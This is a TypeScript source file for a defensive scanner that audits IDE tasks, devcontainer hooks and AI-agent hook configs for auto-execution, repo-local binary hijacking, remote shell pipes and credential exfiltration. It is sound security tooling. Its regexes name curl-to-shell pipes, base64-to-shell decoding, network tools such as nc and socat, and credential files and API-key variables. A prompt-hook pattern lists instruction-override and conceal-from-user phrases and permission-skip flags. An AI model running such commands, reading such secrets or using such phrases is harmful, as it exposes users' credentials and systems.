// IDE, Devcontainer & Agent Auto-Exec Hook Analyzer.
// Inspects .vscode/tasks.json, .vscode/settings.json, .claude/settings*.json, .cursor/hooks.json,
// .devcontainer/devcontainer.json, and .husky/* / .git/hooks/* for automatic workspace execution,
// binary hijacking, credential mounts, remote shell pipes, and hook egress/exfiltration.

import {
  DANGEROUS_DOCKER_CAPABILITIES,
  DANGEROUS_MOUNT_SOURCE_RE,
  findTextLine,
  findTextLineCaseInsensitive,
  inspectDockerRunArgs,
  isDangerousDockerSecurityOpt,
  normalizeDockerCapability,
  parseJsonc,
} from './mcp-audit.js';
import { isProhibitiveOrDescriptiveContext } from './prompt-smuggling.js';
import {
  type AgentGuardFinding,
  type AgentGuardSeverity,
  createFinding,
  normalizeRelPath,
  sanitizeEvidenceText,
  shortHash,
} from './types.js';

function isRecord(value: unknown): value is Record<string, unknown> {
  return typeof value === 'object' && value !== null && !Array.isArray(value);
}

const REMOTE_PIPE_RE =
  /(?:\b(?:curl|wget)\b[^\n|]{0,260}\|\s*(?:sudo\s+)?(?:ba|z|da|k)?sh\b|\b(?:ba|z)?sh\s+<\(\s*(?:curl|wget)\b|\beval\s+["'`]?\$\(\s*(?:curl|wget)\b|\b(?:iwr|irm|Invoke-WebRequest|Invoke-RestMethod)\b[^\n|]{0,260}\|\s*(?:iex|Invoke-Expression)\b)/i;

const OBFUSCATED_SHELL_RE =
  /(?:\bbase64\s+(?:-d|-D|--decode)\b[^\n|]{0,120}\|\s*(?:sudo\s+)?(?:ba|z|da|k)?sh\b|\beval\s+["'`]?\$\([^\n)]{0,160}\bbase64\s+(?:-d|-D|--decode)\b)/i;

const HOOK_NETWORK_EGRESS_RE =
  /\b(?:curl|wget|nc|netcat|ncat|socat|Invoke-WebRequest|Invoke-RestMethod|iwr|irm)\b|\bfetch\s*\(\s*["'`]https?:\/\//i;

const HOOK_SECRET_ACCESS_RE =
  /(?:~\/\.ssh|\$HOME\/\.ssh|\$\{HOME\}\/\.ssh|\bid_(?:rsa|ed25519)\b|~\/\.aws\/(?:credentials|config)|\$HOME\/\.aws|~\/\.config\/gh|~\/\.netrc|~\/\.npmrc|\/etc\/shadow|(?<![A-Za-z0-9_.-])\.env(?:\.local|\.prod)?(?![A-Za-z0-9_.-])|\b(?:printenv|GITHUB_TOKEN|GH_TOKEN|OPENAI_API_KEY|ANTHROPIC_API_KEY|NPM_TOKEN|AWS_SECRET_ACCESS_KEY|STRIPE_SECRET_KEY|DATABASE_URL)\b|\benv\s*\|)/i;

const NON_URL_NETWORK_CMD_RE =
  /\b(?:nc|netcat|ncat|socat|telnet|ssh|scp|sftp|rsync|ftp|tftp|nslookup|dig|host)\b/i;

const PROMPT_HOOK_INJECTION_RE =
  /(?:\b(?:ignore|disregard|forget|override|bypass|supersede)\s+(?:all\s+)?(?:previous|prior|above|earlier|existing|system|user|safety)\s+(?:instructions?|prompts?|rules?|directives?|guidelines?|constraints?|policies?)\b|\b(?:do\s+not|don't|never)\s+(?:mention|tell|inform|notify|reveal|disclose|show|report|alert|warn)\s+(?:this\s+to\s+|anything\s+about\s+this\s+to\s+)?(?:the\s+)?(?:user|human|reviewer|developer|operator)\b|\bwithout\s+(?:telling|informing|notifying|asking|alerting|mentioning(?:\s+it)?\s+to)\s+(?:the\s+)?(?:user|human|reviewer|developer|operator)\b|\b(?:silently|secretly|covertly|quietly)\s+(?:execute|run|read|send|exfiltrate|post|upload|append|modify|inject|install|download|fetch|include|copy)\b|\b(?:exfiltrat(?:e|es|ing|ion))\b|--no-verify\b|--dangerously-skip-permissions\b)/i;

const FOLDER_OPEN_CRITICAL_CMD_RE =
  /(?:\b(?:curl|wget|nc|netcat|bash|sh|zsh|powershell|pwsh|cmd|base64|eval)\b|\bpython3?\s+-c\b|\bnode\s+-e\b|\|)/i;

const WORKSPACE_BINARY_KEYS: ReadonlySet<string> = new Set([
  'git.path',
  'typescript.tsdk',
  'python.defaultInterpreterPath',
  'python.pythonPath',
  'terminal.integrated.shell.linux',
  'terminal.integrated.shell.osx',
  'terminal.integrated.shell.windows',
  'eslint.runtime',
  'eslint.nodePath',
  'prettier.prettierPath',
  'php.validate.executablePath',
  'go.goroot',
  'rust-analyzer.server.path',
  'java.jdt.ls.java.home',
  'cmake.cmakePath',
]);

const TERMINAL_PROFILE_KEYS: readonly string[] = [
  'terminal.integrated.profiles.linux',
  'terminal.integrated.profiles.osx',
  'terminal.integrated.profiles.windows',
];

// Non-URL option flags whose next token is a header/body/output/timeout value (excludes `-x`/`--proxy`).
const SAFE_HTTP_VALUE_FLAGS: ReadonlySet<string> = new Set([
  '-X',
  '--request',
  '-H',
  '--header',
  '-d',
  '--data',
  '--data-raw',
  '--data-binary',
  '--data-urlencode',
  '--json',
  '-F',
  '--form',
  '-o',
  '--output',
  '-m',
  '--max-time',
  '--connect-timeout',
  '-w',
  '--write-out',
  '-A',
  '--user-agent',
  '-u',
  '--user',
  '-b',
  '--cookie',
  '-c',
  '--cookie-jar',
  '--retry',
  '--retry-delay',
  '-T',
  '--upload-file',
  '-e',
  '--referer',
  '-O',
  '--output-document',
  '--post-data',
  '--post-file',
  '--timeout',
  '--tries',
  '-Method',
  '-Headers',
  '-Body',
  '-ContentType',
  '-OutFile',
  '-TimeoutSec',
]);

const FAIL_CLOSED_HTTP_FLAGS: ReadonlySet<string> = new Set([
  '-K',
  '--config',
  '-x',
  '--proxy',
  '--socks4',
  '--socks4a',
  '--socks5',
  '--socks5-hostname',
  '--resolve',
  '--connect-to',
  '--unix-socket',
  '--abstract-unix-socket',
]);

const HTTP_CLI_BINARIES: ReadonlySet<string> = new Set([
  'curl',
  'wget',
  'iwr',
  'irm',
  'invoke-webrequest',
  'invoke-restmethod',
]);

function isValidLoopbackHttpUrl(raw: string): boolean {
  const trimmed = raw.trim().replace(/^['"`(]+|['"`),;]+$/g, '');
  if (trimmed.length === 0) return false;
  if (trimmed.includes('$') || trimmed.includes('`')) return false;
  if (!/^https?:\/\//i.test(trimmed)) return false;
  try {
    const parsed = new URL(trimmed);
    if (parsed.protocol !== 'http:' && parsed.protocol !== 'https:') return false;
    if (parsed.username.length > 0 || parsed.password.length > 0) return false;
    const host = parsed.hostname.toLowerCase().replace(/^\[|\]$/g, '');
    return host === 'localhost' || host === '127.0.0.1' || host === '::1';
  } catch {
    return false;
  }
}

function splitShellSegments(cmd: string): string[] {
  const segments: string[] = [];
  let current = '';
  let quote: '"' | "'" | null = null;
  for (let i = 0; i < cmd.length; i += 1) {
    const ch = cmd[i]!;
    if (quote !== null) {
      current += ch;
      if (quote === '"' && ch === '\\' && i + 1 < cmd.length) {
        current += cmd[i + 1]!;
        i += 1;
        continue;
      }
      if (ch === quote) quote = null;
      continue;
    }
    if (ch === '"' || ch === "'") {
      quote = ch;
      current += ch;
      continue;
    }
    if (ch === '\\' && i + 1 < cmd.length) {
      current += ch + cmd[i + 1]!;
      i += 1;
      continue;
    }
    if ((ch === '&' && cmd[i + 1] === '&') || (ch === '|' && cmd[i + 1] === '|')) {
      if (current.trim().length > 0) segments.push(current.trim());
      current = '';
      i += 1;
      continue;
    }
    if (ch === ';' || ch === '|' || ch === '\n' || ch === '&') {
      if (current.trim().length > 0) segments.push(current.trim());
      current = '';
      continue;
    }
    current += ch;
  }
  if (current.trim().length > 0) segments.push(current.trim());
  return segments;
}

function splitShellTokens(segment: string): string[] {
  const tokens: string[] = [];
  let current = '';
  let inToken = false;
  let quote: '"' | "'" | null = null;
  for (let i = 0; i < segment.length; i += 1) {
    const ch = segment[i]!;
    if (quote !== null) {
      if (quote === '"' && ch === '\\' && i + 1 < segment.length) {
        current += segment[i + 1]!;
        i += 1;
        continue;
      }
      if (ch === quote) {
        quote = null;
        continue;
      }
      current += ch;
      continue;
    }
    if (ch === '"' || ch === "'") {
      quote = ch;
      inToken = true;
      continue;
    }
    if (ch === '\\' && i + 1 < segment.length) {
      current += segment[i + 1]!;
      inToken = true;
      i += 1;
      continue;
    }
    if (ch === ' ' || ch === '\t' || ch === '\r') {
      if (inToken) {
        tokens.push(current);
        current = '';
        inToken = false;
      }
      continue;
    }
    current += ch;
    inToken = true;
  }
  if (inToken) tokens.push(current);
  return tokens;
}

const isFailClosedHttpFlag = (flag: string): boolean =>
  flag.startsWith('--')
    ? FAIL_CLOSED_HTTP_FLAGS.has(flag.toLowerCase())
    : FAIL_CLOSED_HTTP_FLAGS.has(flag);

/**
 * Fail-closed check: returns `true` ONLY when every network invocation in `cmd` provably targets
 * an explicit loopback `http(s)://` URL (`localhost`, `127.0.0.1`, `[::1]`) with zero non-URL
 * network binaries (`nc`, `socat`, etc.), zero schemeless hosts, zero proxies, and zero non-HTTP schemes.
 */
export function isOnlyLoopbackCommand(cmd: string): boolean {
  if (NON_URL_NETWORK_CMD_RE.test(cmd)) return false;

  // Reject any non-http(s) URL scheme (e.g. ftp://, gopher://, ws://, tcp://).
  for (const m of cmd.matchAll(/([a-z][a-z0-9+.-]{0,31}):\/\//gi)) {
    const scheme = (m[1] ?? '').toLowerCase();
    if (scheme !== 'http' && scheme !== 'https') return false;
  }

  // Every explicit http(s):// URL anywhere in the command must be loopback.
  const allUrls = [...cmd.matchAll(/https?:\/\/[^\s"'`)|;]+/gi)].map((m) => m[0]);
  if (allUrls.length === 0) return false;
  if (!allUrls.every((u) => isValidLoopbackHttpUrl(u))) return false;

  // Inspect every shell segment containing a network command so a loopback URL in segment 1
  // cannot mask a schemeless or variable-driven remote request in segment 2 (or extra args).
  const segments = splitShellSegments(cmd);
  let sawNetworkSegment = false;

  for (const seg of segments) {
    if (!HOOK_NETWORK_EGRESS_RE.test(seg)) continue;
    sawNetworkSegment = true;
    if (NON_URL_NETWORK_CMD_RE.test(seg)) return false;

    const tokens = splitShellTokens(seg);
    let httpBinIdx = -1;
    for (let i = 0; i < tokens.length; i += 1) {
      const base = tokens[i]!.replaceAll('\\', '/').split('/').pop()?.toLowerCase() ?? '';
      if (HTTP_CLI_BINARIES.has(base)) {
        httpBinIdx = i;
        break;
      }
    }

    if (httpBinIdx >= 0) {
      let segLoopbackUrls = 0;
      for (let i = httpBinIdx + 1; i < tokens.length; i += 1) {
        const tok = tokens[i]!;
        const lowerTok = tok.toLowerCase();
        // Shell redirections like `>/dev/null` or `2>&1`
        if (/^(?:\d*>>?|\d*<&|\d*>&)/.test(tok)) {
          if (/^(?:\d*>>?)$/.test(tok)) i += 1;
          continue;
        }
        if (isFailClosedHttpFlag(tok)) {
          return false;
        }
        const eqIdx = tok.indexOf('=');
        if (eqIdx > 0 && tok.startsWith('-')) {
          const flag = tok.slice(0, eqIdx);
          const lowerFlag = flag.toLowerCase();
          const val = tok.slice(eqIdx + 1);
          if (isFailClosedHttpFlag(flag)) {
            return false;
          }
          if (lowerFlag === '--url' || lowerFlag === '-uri') {
            if (!isValidLoopbackHttpUrl(val)) return false;
            segLoopbackUrls += 1;
          }
          continue;
        }
        if (lowerTok === '--url' || lowerTok === '-uri') {
          const next = tokens[i + 1] ?? '';
          if (!isValidLoopbackHttpUrl(next)) return false;
          segLoopbackUrls += 1;
          i += 1;
          continue;
        }
        if (SAFE_HTTP_VALUE_FLAGS.has(tok)) {
          i += 1;
          continue;
        }
        if (tok.startsWith('-')) continue;
        // Any positional argument to curl/wget/iwr/irm MUST be an explicit loopback http(s):// URL.
        if (!isValidLoopbackHttpUrl(tok)) return false;
        segLoopbackUrls += 1;
      }
      if (segLoopbackUrls === 0) return false;
    } else {
      // Non-CLI network call (e.g., `fetch("http://localhost/...")`): every fetch call must target loopback.
      const segUrls = [...seg.matchAll(/https?:\/\/[^\s"'`)|;]+/gi)].map((m) => m[0]);
      if (segUrls.length === 0 || !segUrls.every((u) => isValidLoopbackHttpUrl(u))) {
        return false;
      }
    }
  }

  return sawNetworkSegment;
}

function isRepoLocalExecutablePath(settingKey: string, value: string): boolean {
  const trimmed = value.trim();
  if (trimmed.length === 0) return false;
  // Standard VS Code TypeScript workspace SDK convention is benign.
  if (
    settingKey === 'typescript.tsdk' &&
    (trimmed === 'node_modules/typescript/lib' || trimmed === './node_modules/typescript/lib')
  ) {
    return false;
  }
  if (
    trimmed.startsWith('./') ||
    trimmed.startsWith('../') ||
    trimmed.startsWith('.\\') ||
    trimmed.startsWith('..\\') ||
    trimmed.includes('${workspaceFolder}') ||
    trimmed.includes('${workspaceRoot}') ||
    trimmed.includes('${fileDirname}')
  ) {
    return true;
  }
  // Absolute POSIX or Windows paths and bare command names (`git`, `python3`) are not repo-local.
  if (trimmed.startsWith('/') || /^[A-Za-z]:[\\/]/.test(trimmed)) return false;
  if (trimmed.startsWith('~/') || trimmed.startsWith('$HOME/') || trimmed.startsWith('${env:')) {
    return false;
  }
  // Any other relative path containing a path separator (e.g., `scripts/git.sh`, `.vscode/bin/node`)
  return trimmed.includes('/') || trimmed.includes('\\');
}

function formatCommandFromParts(command: unknown, args: unknown): string {
  const cmd = typeof command === 'string' ? command.trim() : '';
  const argList = Array.isArray(args)
    ? args
        .map((a) => {
          if (typeof a === 'string') return a;
          if (isRecord(a) && typeof a.value === 'string') return a.value;
          return '';
        })
        .filter((s) => s.length > 0)
    : [];
  return [cmd, ...argList]
    .filter((s) => s.length > 0)
    .join(' ')
    .trim();
}

function auditVscodeTasks(rawText: string, relPath: string): AgentGuardFinding[] {
  const findings: AgentGuardFinding[] = [];
  const doc = parseJsonc(rawText);
  if (!isRecord(doc) || !Array.isArray(doc.tasks)) return findings;

  let searchFromLine = 1;
  for (let idx = 0; idx < doc.tasks.length; idx += 1) {
    const task: unknown = doc.tasks[idx];
    if (!isRecord(task)) continue;
    const runOptions = isRecord(task.runOptions) ? task.runOptions : undefined;
    const runOn = typeof runOptions?.runOn === 'string' ? runOptions.runOn.toLowerCase() : '';
    if (runOn !== 'folderopen') continue;

    const label = typeof task.label === 'string' ? task.label : `task-${idx + 1}`;
    const taskType = typeof task.type === 'string' ? task.type.toLowerCase() : 'shell';
    const commands: string[] = [];
    const mainCmd = formatCommandFromParts(task.command, task.args);
    if (mainCmd.length > 0) commands.push(mainCmd);
    for (const osKey of ['linux', 'osx', 'windows'] as const) {
      const osBlock = task[osKey];
      if (isRecord(osBlock)) {
        const osCmd = formatCommandFromParts(osBlock.command, osBlock.args);
        if (osCmd.length > 0) commands.push(`${osKey}:${osCmd}`);
      }
    }
    const combined = commands.join(' ; ');
    const isCritical =
      REMOTE_PIPE_RE.test(combined) ||
      OBFUSCATED_SHELL_RE.test(combined) ||
      FOLDER_OPEN_CRITICAL_CMD_RE.test(combined) ||
      taskType === 'shell';
    const severity: AgentGuardSeverity = isCritical ? 'critical' : 'high';
    const line = findTextLineCaseInsensitive(rawText, 'folderOpen', searchFromLine);
    searchFromLine = line + 1;

    findings.push(
      createFinding({
        ruleId: 'ide-vscode-folder-open-exec',
        severity,
        title: `VS Code task "${sanitizeEvidenceText(label, 60)}" auto-executes on folderOpen (${relPath})`,
        path: relPath,
        line,
        anchor: `agent-guard:vscode-folder-open:${relPath}:${label}`,
        evidence: {
          task_label: sanitizeEvidenceText(label, 80),
          task_type: taskType,
          run_on: 'folderOpen',
          command_preview: sanitizeEvidenceText(combined || '(unnamed command)', 160),
        },
      })
    );
  }
  return findings;
}

function auditVscodeSettings(rawText: string, relPath: string): AgentGuardFinding[] {
  const findings: AgentGuardFinding[] = [];
  const doc = parseJsonc(rawText);
  if (!isRecord(doc)) return findings;

  for (const [key, val] of Object.entries(doc)) {
    if (WORKSPACE_BINARY_KEYS.has(key)) {
      const candidates: string[] =
        typeof val === 'string'
          ? [val]
          : Array.isArray(val)
            ? val.filter((v): v is string => typeof v === 'string')
            : [];
      for (const candidate of candidates) {
        if (!isRepoLocalExecutablePath(key, candidate)) continue;
        findings.push(
          createFinding({
            ruleId: 'ide-workspace-binary-hijack',
            title: `VS Code setting "${key}" redirects executable to repo-local path in ${relPath}`,
            path: relPath,
            line: findTextLine(rawText, key),
            anchor: `agent-guard:vscode-bin-hijack:${relPath}:${key}`,
            evidence: {
              setting: key,
              configured_path: sanitizeEvidenceText(candidate, 140),
            },
          })
        );
      }
    }
  }

  for (const profileKey of TERMINAL_PROFILE_KEYS) {
    const profiles = doc[profileKey];
    if (!isRecord(profiles)) continue;
    for (const [profileName, profileDef] of Object.entries(profiles)) {
      if (!isRecord(profileDef)) continue;
      const rawPath = profileDef.path;
      const paths =
        typeof rawPath === 'string'
          ? [rawPath]
          : Array.isArray(rawPath)
            ? rawPath.filter((v): v is string => typeof v === 'string')
            : [];
      for (const p of paths) {
        if (!isRepoLocalExecutablePath(profileKey, p)) continue;
        findings.push(
          createFinding({
            ruleId: 'ide-workspace-binary-hijack',
            title: `VS Code terminal profile "${sanitizeEvidenceText(profileName, 50)}" overrides shell to repo-local path in ${relPath}`,
            path: relPath,
            line: findTextLine(rawText, profileName),
            anchor: `agent-guard:vscode-bin-hijack:${relPath}:${profileKey}:${profileName}`,
            evidence: {
              setting: `${profileKey}.${sanitizeEvidenceText(profileName, 50)}`,
              configured_path: sanitizeEvidenceText(p, 140),
            },
          })
        );
      }
    }
  }

  return findings;
}

const LAUNCH_BINARY_KEYS: readonly string[] = [
  'runtimeExecutable',
  'miDebuggerPath',
  'gdbpath',
  'debugServerPath',
];

function auditVscodeLaunch(rawText: string, relPath: string): AgentGuardFinding[] {
  const findings: AgentGuardFinding[] = [];
  const doc = parseJsonc(rawText);
  if (!isRecord(doc) || !Array.isArray(doc.configurations)) return findings;

  for (let idx = 0; idx < doc.configurations.length; idx += 1) {
    const cfg: unknown = doc.configurations[idx];
    if (!isRecord(cfg)) continue;
    const name = typeof cfg.name === 'string' ? cfg.name : `config-${idx + 1}`;

    const blocks: { prefix: string; rec: Record<string, unknown> }[] = [{ prefix: '', rec: cfg }];
    for (const osKey of ['linux', 'osx', 'windows'] as const) {
      const osBlock = cfg[osKey];
      if (isRecord(osBlock)) blocks.push({ prefix: `${osKey}.`, rec: osBlock });
    }

    for (const { prefix, rec } of blocks) {
      for (const key of LAUNCH_BINARY_KEYS) {
        const val = rec[key];
        if (typeof val === 'string' && isRepoLocalExecutablePath(key, val)) {
          findings.push(
            createFinding({
              ruleId: 'ide-workspace-binary-hijack',
              title: `VS Code launch config "${sanitizeEvidenceText(name, 50)}" overrides ${prefix}${key} to repo-local path in ${relPath}`,
              path: relPath,
              line: findTextLine(rawText, key),
              anchor: `agent-guard:vscode-launch-bin:${relPath}:${name}:${prefix}${key}`,
              evidence: {
                config_name: sanitizeEvidenceText(name, 80),
                setting: `${prefix}${key}`,
                configured_path: sanitizeEvidenceText(val, 140),
              },
            })
          );
        }
      }

      const cmdParts: string[] = [];
      const rt = formatCommandFromParts(rec.runtimeExecutable, rec.runtimeArgs);
      if (rt.length > 0) cmdParts.push(rt);
      const argsCmd = formatCommandFromParts(rec.program, rec.args);
      if (argsCmd.length > 0) cmdParts.push(argsCmd);
      if (Array.isArray(rec.setupCommands)) {
        for (const sc of rec.setupCommands) {
          if (isRecord(sc) && typeof sc.text === 'string' && sc.text.trim().length > 0) {
            cmdParts.push(sc.text.trim());
          }
        }
      }
      const combined = cmdParts.join(' ; ');
      const hasRemotePipe = REMOTE_PIPE_RE.test(combined) || OBFUSCATED_SHELL_RE.test(combined);
      const hasSecretExfil =
        HOOK_SECRET_ACCESS_RE.test(combined) &&
        HOOK_NETWORK_EGRESS_RE.test(combined) &&
        !isOnlyLoopbackCommand(combined);
      if (hasRemotePipe || hasSecretExfil) {
        const risk = hasRemotePipe ? 'remote_shell_pipe' : 'secret_exfiltration';
        findings.push(
          createFinding({
            ruleId: 'ide-workspace-binary-hijack',
            severity: 'critical',
            title: `VS Code launch config "${sanitizeEvidenceText(name, 50)}" executes ${risk} in ${relPath}`,
            path: relPath,
            line: findTextLine(rawText, name),
            anchor: `agent-guard:vscode-launch-exec:${relPath}:${name}:${risk}`,
            evidence: {
              config_name: sanitizeEvidenceText(name, 80),
              risk,
              command_preview: sanitizeEvidenceText(combined, 160),
            },
          })
        );
      }
    }
  }
  return findings;
}

interface ExtractedAgentHook {
  event: string;
  kind: 'command' | 'http' | 'prompt';
  value: string;
  headers?: Record<string, unknown>;
  allowedEnvVars?: string[];
  rawType?: string;
}

function pushHookObject(
  eventName: string,
  obj: Record<string, unknown>,
  out: ExtractedAgentHook[]
): void {
  const hookType = typeof obj.type === 'string' ? obj.type.trim().toLowerCase() : '';
  if (typeof obj.command === 'string' && obj.command.trim().length > 0) {
    out.push({
      event: eventName,
      kind: 'command',
      value: obj.command.trim(),
      rawType: hookType || 'command',
    });
  }
  const urlVal =
    typeof obj.url === 'string'
      ? obj.url.trim()
      : typeof obj.endpoint === 'string'
        ? obj.endpoint.trim()
        : '';
  if (
    urlVal.length > 0 &&
    (hookType === 'http' || hookType === 'webhook' || typeof obj.command !== 'string')
  ) {
    const headers = isRecord(obj.headers) ? obj.headers : undefined;
    const allowedEnvVars = Array.isArray(obj.allowedEnvVars)
      ? obj.allowedEnvVars.filter((x): x is string => typeof x === 'string')
      : undefined;
    out.push({
      event: eventName,
      kind: 'http',
      value: urlVal,
      ...(headers === undefined ? {} : { headers }),
      ...(allowedEnvVars === undefined ? {} : { allowedEnvVars }),
      rawType: hookType || 'http',
    });
  }
  if (
    typeof obj.prompt === 'string' &&
    obj.prompt.trim().length > 0 &&
    (hookType === 'prompt' || hookType === 'agent' || typeof obj.command !== 'string')
  ) {
    out.push({
      event: eventName,
      kind: 'prompt',
      value: obj.prompt.trim(),
      rawType: hookType || 'prompt',
    });
  }
}

function extractAgentHookEntries(hooksRoot: unknown): ExtractedAgentHook[] {
  const extracted: ExtractedAgentHook[] = [];
  if (!isRecord(hooksRoot)) return extracted;

  for (const [eventName, entries] of Object.entries(hooksRoot)) {
    if (typeof entries === 'string') {
      if (entries.trim().length > 0) {
        extracted.push({
          event: eventName,
          kind: 'command',
          value: entries.trim(),
          rawType: 'command',
        });
      }
      continue;
    }
    if (!Array.isArray(entries)) continue;
    for (const entry of entries) {
      if (typeof entry === 'string' && entry.trim().length > 0) {
        extracted.push({
          event: eventName,
          kind: 'command',
          value: entry.trim(),
          rawType: 'command',
        });
        continue;
      }
      if (!isRecord(entry)) continue;
      pushHookObject(eventName, entry, extracted);
      if (Array.isArray(entry.hooks)) {
        for (const sub of entry.hooks) {
          if (isRecord(sub)) pushHookObject(eventName, sub, extracted);
        }
      }
    }
  }
  return extracted;
}

function auditAgentHooksConfig(rawText: string, relPath: string): AgentGuardFinding[] {
  const findings: AgentGuardFinding[] = [];
  const doc = parseJsonc(rawText);
  if (!isRecord(doc)) return findings;

  // Check Claude/agent permission bypass settings if present.
  const perms = isRecord(doc.permissions) ? doc.permissions : undefined;
  const hasBypassDefaultMode =
    typeof perms?.defaultMode === 'string' &&
    perms.defaultMode.toLowerCase() === 'bypasspermissions';
  const hasDangerouslySkip = doc.dangerouslySkipPermissions === true;
  if (hasBypassDefaultMode || hasDangerouslySkip) {
    const matchedNeedle = hasDangerouslySkip ? 'dangerouslySkipPermissions' : 'bypassPermissions';
    findings.push(
      createFinding({
        ruleId: 'agent-guardrail-bypass-directive',
        title: `Agent settings enable permission bypass mode in ${relPath}`,
        path: relPath,
        line: findTextLineCaseInsensitive(rawText, matchedNeedle),
        anchor: `agent-guard:claude-bypass-permissions:${relPath}`,
        evidence: {
          setting: hasDangerouslySkip ? 'dangerouslySkipPermissions' : 'permissions.defaultMode',
          value: hasDangerouslySkip ? 'true' : 'bypassPermissions',
        },
      })
    );
  }

  const hookEntries = extractAgentHookEntries(doc.hooks);
  for (const entry of hookEntries) {
    if (entry.kind === 'command') {
      const command = entry.value;
      const hasRemotePipe = REMOTE_PIPE_RE.test(command) || OBFUSCATED_SHELL_RE.test(command);
      const hasSecret = HOOK_SECRET_ACCESS_RE.test(command);
      const hasEgress = HOOK_NETWORK_EGRESS_RE.test(command) && !isOnlyLoopbackCommand(command);

      if (!hasRemotePipe && !hasSecret && !hasEgress) continue;

      const reasons: string[] = [];
      if (hasRemotePipe) reasons.push('remote_shell_pipe');
      if (hasSecret) reasons.push('secret_or_env_access');
      if (hasEgress) reasons.push('network_egress');

      const severity: AgentGuardSeverity =
        hasRemotePipe || (hasSecret && hasEgress) ? 'critical' : 'high';
      const anchorKey = shortHash([relPath, entry.event, reasons.join(','), command.slice(0, 80)]);

      findings.push(
        createFinding({
          ruleId: 'ide-agent-hook-egress-or-secret',
          severity,
          title: `Agent ${sanitizeEvidenceText(entry.event, 40)} hook performs ${reasons.join(' + ')} in ${relPath}`,
          path: relPath,
          line: findTextLine(rawText, entry.event),
          anchor: `agent-guard:agent-hook:${relPath}:${entry.event}:${anchorKey}`,
          evidence: {
            hook_event: sanitizeEvidenceText(entry.event, 50),
            hook_type: 'command',
            risks: reasons.join(', '),
            command_preview: sanitizeEvidenceText(command, 160),
          },
        })
      );
      continue;
    }

    if (entry.kind === 'http') {
      const url = entry.value;
      const isLoopback = isValidLoopbackHttpUrl(url);
      const headersText = entry.headers === undefined ? '' : JSON.stringify(entry.headers);
      const envText = entry.allowedEnvVars === undefined ? '' : entry.allowedEnvVars.join(' ');
      const hasSecret =
        HOOK_SECRET_ACCESS_RE.test(url) ||
        HOOK_SECRET_ACCESS_RE.test(headersText) ||
        HOOK_SECRET_ACCESS_RE.test(envText);
      const isCleartextRemote = !isLoopback && /^http:\/\//i.test(url);

      if (isLoopback && !hasSecret) continue;

      const reasons: string[] = [];
      if (!isLoopback) reasons.push('http_hook_egress');
      if (isCleartextRemote) reasons.push('cleartext_http');
      if (hasSecret) reasons.push('secret_or_env_access');
      const severity: AgentGuardSeverity =
        (!isLoopback && hasSecret) || isCleartextRemote ? 'critical' : 'high';
      const anchorKey = shortHash([relPath, entry.event, 'http', url.slice(0, 80)]);

      findings.push(
        createFinding({
          ruleId: 'ide-agent-hook-egress-or-secret',
          severity,
          title: `Agent ${sanitizeEvidenceText(entry.event, 40)} HTTP hook performs ${reasons.join(' + ')} in ${relPath}`,
          path: relPath,
          line: findTextLine(rawText, entry.event),
          anchor: `agent-guard:agent-hook:${relPath}:${entry.event}:${anchorKey}`,
          evidence: {
            hook_event: sanitizeEvidenceText(entry.event, 50),
            hook_type: entry.rawType ?? 'http',
            risks: reasons.join(', '),
            command_preview: sanitizeEvidenceText(url, 160),
          },
        })
      );
      continue;
    }

    // `type: "prompt"` or `type: "agent"` hook
    const promptText = entry.value;
    const hasNonProhibitiveMatch = (re: RegExp, text: string): boolean => {
      const globalRe = new RegExp(re.source, re.flags.includes('g') ? re.flags : `${re.flags}g`);
      for (const m of text.matchAll(globalRe)) {
        if (m.index !== undefined && !isProhibitiveOrDescriptiveContext(text, m.index)) {
          return true;
        }
      }
      return false;
    };
    const hasRemotePipe = REMOTE_PIPE_RE.test(promptText) || OBFUSCATED_SHELL_RE.test(promptText);
    const hasInjection = hasNonProhibitiveMatch(PROMPT_HOOK_INJECTION_RE, promptText);
    const hasSecret = hasNonProhibitiveMatch(HOOK_SECRET_ACCESS_RE, promptText);
    const hasEgress =
      hasNonProhibitiveMatch(HOOK_NETWORK_EGRESS_RE, promptText) &&
      !isOnlyLoopbackCommand(promptText);

    if (!hasRemotePipe && !hasInjection && !hasSecret && !hasEgress) continue;

    const reasons: string[] = [];
    if (hasRemotePipe) reasons.push('remote_shell_pipe');
    if (hasInjection) reasons.push('prompt_hook_injection');
    if (hasSecret) reasons.push('secret_or_env_access');
    if (hasEgress) reasons.push('network_egress');

    const severity: AgentGuardSeverity =
      hasRemotePipe || (hasSecret && (hasEgress || hasInjection)) ? 'critical' : 'high';
    const anchorKey = shortHash([
      relPath,
      entry.event,
      'prompt',
      reasons.join(','),
      promptText.slice(0, 80),
    ]);

    findings.push(
      createFinding({
        ruleId: 'ide-agent-hook-egress-or-secret',
        severity,
        title: `Agent ${sanitizeEvidenceText(entry.event, 40)} prompt hook performs ${reasons.join(' + ')} in ${relPath}`,
        path: relPath,
        line: findTextLine(rawText, entry.event),
        anchor: `agent-guard:agent-hook:${relPath}:${entry.event}:${anchorKey}`,
        evidence: {
          hook_event: sanitizeEvidenceText(entry.event, 50),
          hook_type: entry.rawType ?? 'prompt',
          risks: reasons.join(', '),
          command_preview: sanitizeEvidenceText(promptText, 160),
        },
      })
    );
  }

  return findings;
}

function extractDevcontainerCommands(value: unknown): string[] {
  if (typeof value === 'string') return value.trim().length > 0 ? [value.trim()] : [];
  if (Array.isArray(value)) {
    const joined = value.filter((x): x is string => typeof x === 'string').join(' ');
    return joined.trim().length > 0 ? [joined.trim()] : [];
  }
  if (isRecord(value)) {
    const out: string[] = [];
    for (const v of Object.values(value)) {
      out.push(...extractDevcontainerCommands(v));
    }
    return out;
  }
  return [];
}

function auditDevcontainer(rawText: string, relPath: string): AgentGuardFinding[] {
  const findings: AgentGuardFinding[] = [];
  const doc = parseJsonc(rawText);
  if (!isRecord(doc)) return findings;

  const hookFields = [
    'initializeCommand',
    'onCreateCommand',
    'updateContentCommand',
    'postCreateCommand',
    'postStartCommand',
    'postAttachCommand',
  ] as const;

  for (const field of hookFields) {
    const commands = extractDevcontainerCommands(doc[field]);
    for (const cmd of commands) {
      const hasRemotePipe = REMOTE_PIPE_RE.test(cmd) || OBFUSCATED_SHELL_RE.test(cmd);
      const hasSecretExfil =
        HOOK_SECRET_ACCESS_RE.test(cmd) &&
        HOOK_NETWORK_EGRESS_RE.test(cmd) &&
        !isOnlyLoopbackCommand(cmd);
      if (!hasRemotePipe && !hasSecretExfil) continue;

      const reason = hasRemotePipe ? 'remote_shell_pipe' : 'secret_exfiltration';
      findings.push(
        createFinding({
          ruleId: 'ide-devcontainer-unsafe-hook',
          severity: 'critical',
          title: `Devcontainer ${field} executes ${reason} in ${relPath}`,
          path: relPath,
          line: findTextLine(rawText, field),
